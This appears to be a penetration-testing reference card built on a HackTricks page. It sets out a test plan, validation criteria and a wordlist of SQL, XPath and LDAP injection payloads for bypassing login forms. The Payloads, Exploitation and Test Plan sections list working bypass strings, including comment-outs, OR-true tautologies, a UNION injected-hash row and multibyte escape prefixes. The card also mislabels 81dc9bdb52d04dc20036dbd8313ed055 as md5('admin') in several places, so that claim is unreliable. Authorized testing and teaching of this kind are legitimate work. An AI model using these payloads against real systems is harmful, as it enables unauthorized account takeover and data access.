# SQL/XPath/LDAP Login Bypass Payload Wordlist

`pentesting-web/login-bypass/sql-login-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/login-bypass/sql-login-bypass.md)

> A mixed authentication-bypass wordlist of SQL, XPath and LDAP injection payloads plus common credentials for defeating login WHERE-clause checks and targeting specific accounts.

## Fire when you see (fingerprints)
- A login/authentication form building a WHERE username=.. AND password=.. query
- Backend DB/directory language varies (MySQL # comments, -- requires trailing whitespace; XPath; LDAP)
- Successful redirect / changed response after injecting OR-true payload


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a login/auth form (or JSON auth API) builds one `WHERE username=.. AND password=..` check — point at the exact POST params and the distinguishable auth-fail vs auth-success response · *expect:* a username+password sink with a stable fail baseline (same status/length/redirect on wrong creds) · *→* pass: P1 · fail: no WHERE-clause login here, stop.
- [P0.2] register controlled attacker A and a second controlled identity B (both yours); proxy on; capture clean baselines — valid-A login (Set-Cookie + redirect + `/me` identity) and invalid login (exact status/length).

**P1 · Surface mapping**
- [P1.1] enumerate every auth entry point: web login, admin login, JSON/mobile token endpoint, SSO / password-reset "verify" forms — any identity+secret WHERE check. One line per form.
- [P1.2] fingerprint the per-form grammar: SQL (MySQL `#` vs `-- ` whitespace rule), XPath, LDAP, or a separate `password_verify()` step — derive from a lone `'` response, error strings, stack/tech banner.

**P2 · Detection probes**
- [P2.1] *do:* username=`'` (single quote), valid-shaped password · *expect:* 500 / SQL error / length delta vs invalid-login baseline → injectable sink · *→* pass: P2.2 · fail: next angle.
- [P2.2] *do:* OR-true tautology in the right quote/paren variant (`' or 1=1-- -`, `') or ('1'='1`, `" or "1"="1` — see Payloads) · *expect:* authenticated Set-Cookie / success redirect where baseline gave fail · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* comment-out a named account — username `administrator'-- -` (the `-- -` supplies MySQL's required post-`--` whitespace), any password · *expect:* session resolves to that username · *→* pass: P3 · fail: P2.4.
- [P2.4] *do:* if the grammar is non-SQL, fire XPath `'or string-length(name(.))<10 or'` or LDAP `*)(&` / `admin)(!(&(|` · *expect:* auth success → directory/XPath bypass · *→* pass: P3 · fail: P2.5.
- [P2.5] *do:* charset/WAF bypass — multibyte prefix `%bf' Or 1=1 -- 2` where a bare quote was escaped/blocked · *expect:* injection lands where the plain quote failed · *→* pass: P3 · fail: class blocked here, note the control.

**P3 · Confirmation**
- [P3.1] *do:* deterministic one-variable confirm — fire the OR-true/comment payload, then hit an authenticated identity endpoint (`/me`, profile); compare against a negative control (`' AND 1=0-- -` → stays failed) · *expect:* the success payload yields a real session whose identity you verify is NOT A's own row (or is the targeted account) — not merely a redirect · *→* pass: P4. Caveat: if a separate `password_verify()` still runs, a successful query is NOT a bypass — downgrade.

**P4 · Exploitation ladder**
- [P4.1] *do:* comment out the password condition for controlled identity B (`B'-- -`) · *expect:* authenticated session as B without B's password · floor: your own accounts only.
- [P4.2] *do:* target the authorized privileged test account (`<admin>'-- -`) · *expect:* admin-scoped session; stop at proving session identity, take no privileged action.
- [P4.3] *do:* injected-hash row when the app compares a returned hash — `1234 ' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055'` (md5 'admin') · *expect:* auth succeeds against your supplied hash; stop at one successful login.

**P5 · Escalation & chaining**
- [P5.1] login bypass → admin session → ATO of the targeted identity (controlled accounts only; demonstrate access, do not act on it).
- [P5.2] if the quote breaks the query beyond the login clause, pivot to full SQLi (sql-injection/index.html#authentication-bypass, #comments, #injected-hash-authentication-bypass) for a UNION dump; for non-SQL grammars ride xpath-injection.md#authentication-bypass / ldap-injection.md#login-bypass. Pivot condition: error-based/UNION reflects outside the WHERE check.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: valid-A baseline + invalid baseline + the single payload req/resp + resulting session + `/me` output proving the held identity + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (identity actually obtained); if `password_verify()` defeats it, it is not a login bypass.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (WAF quote-filter, charset escaping, `password_verify`) + evidence ref to this card's `## Live results` and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays the injection payload and observes a valid authenticated session that resolves at an identity endpoint (`/me`/profile) to the TARGETED principal — or to a principal that is NOT attacker A's own row — WITHOUT that principal's credentials, repeatably, set against BOTH a negative control (`' AND 1=0-- -` → stays on the fail baseline) AND a logged-out negative control (same request, no session → must be denied). A redirect alone is not the signal; the held identity is verified. Caveat: if a separate `password_verify()` still runs after the query, a successful query is NOT a bypass → downgrade.
- **Success shapes:** SQL OR-true tautology in the right quote/paren variant (`' or 1=1-- -`, `') or ('1'='1`, `" or "1"="1`) and named-account comment-out (`administrator'-- -`, the `-- -` supplying MySQL's post-`--` whitespace); injected-hash row (`1234 ' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055'` = md5('admin'), or sha1('1234') `7110eda4…`); XPath (`'or string-length(name(.))<10 or'`, `'or position()=2 or'`); LDAP (`*)(&`, `admin)(!(&(|`); multibyte charset-escape bypass prefix (`%bf' Or 1=1 -- 2`). `OR 1=1` can authenticate the first/wrong row (non-deterministic without `ORDER BY`) — identity must be verified, not assumed; a non-SQL grammar or a surviving `password_verify` step is `blocked-by-control`, not a negative.
- **Benign proof (floor):** controlled accounts only (attacker A + controlled victim B, or the authorized decoy-admin); fire the payload, confirm the held identity, then STOP — take no privileged action; one successful login, no data walk.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: login bypass → authenticated/admin session → full takeover of another principal (controlled) = Critical; downgrade to not-a-bypass when a separate `password_verify()` defeats the SQL-side comment-out, or band on the identity actually obtained.
- **Fallback:** clean deterministic oracle (a session resolving to another principal at `/me` without their credentials + the `AND 1=0` and logged-out negative controls); the is-this-a-violation judgment grounded in the per-role access map + threat model (three-way verdict) per `VALIDATORS.md §3`.

**Dedup:** per-input · key = each auth entry point (web/admin login, JSON/mobile token, SSO-verify route-template + the username/password sink) — each its own query-parameterization fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject OR-true family and comment-terminators into username/password fields and watch for authenticated session
- Target a named account: submit username administrator'-- - with any password to comment out the password comparison
- Verify which identity the resulting session actually holds (OR 1=1 may return multiple rows; without ORDER BY the first row is non-deterministic) rather than trusting a redirect


## Exploitation
- SQL WHERE-clause comment-out: administrator'-- - preserves username comparison, removes password condition
- OR-true tautologies in many quoting/parenthesis variants (' or '1'='1, ') or ('1'='1, " or "1"="1, oR/comment/encoded forms)
- UNION-based injected credentials: 1234 ' AND 1=0 UNION ALL SELECT 'admin','<md5/sha1 hash>' to supply a known-password row
- XPath bypass expressions: 'or string-length(name(.))<10 or', 'or contains(name,'adm') or', 'or position()=2 or'
- LDAP bypass expressions: *)(&, *)(|(&, admin)(!(&(|, pwd))
- Multibyte/encoded prefixes (%A8%27, %8C%A8%27, %bf') to break out of GBK-style escaping before Or 1=1


## Escalation
- Login bypass -> authenticated/admin session -> account takeover of targeted identity
- Injected-hash row -> control the password value compared when app uses a returned-hash check


## Bypasses
- MySQL comment nuances: # as line comment; -- only a comment when followed by whitespace/control char, hence the -- - form
- Case/whitespace obfuscation: oR, /**/ as space, LimIT, LiKE, || concatenation operator variants
- Multibyte injection prefixes to bypass charset-based quote escaping (%A8%27, %8C%A8%27, %bf')


## Payloads
```
administrator'-- -
' or '1'='1
' or 1=1-- -
') or ('1'='1
" or "1"="1
'oR/**/true-- 2
' AND 1=0 UNION ALL SELECT '', '81dc9bdb52d04dc20036dbd8313ed055' (md5 of 'admin')
ffifdyop
'or string-length(name(.))<10 or'  (XPath)
*)(&  and  admin)(!(&(|  (LDAP)
%bf' Or 1=1 -- 2
```


## Tools
- PayloadsAllTheThings SQL Injection auth-bypass list


## Notes
- This is a mixed unranked wordlist, not an SQL-only ordered sequence; identify the query language first (SQL vs XPath vs LDAP)
- A SQL-side comment-out only removes the SQL password condition; a separate verifier like PHP password_verify() still runs, so a successful query is not always a login bypass
- OR 1=1 can authenticate the wrong user because row order without ORDER BY is not guaranteed
- Hashes in UNION payloads: 81dc9bdb...=md5('admin'), 7110eda4...=sha1('1234')


## Related
- xpath-injection.md#authentication-bypass
- ldap-injection.md#login-bypass
- sql-injection/index.html#authentication-bypass
- sql-injection/index.html#comments
- sql-injection/index.html#injected-hash-authentication-bypass
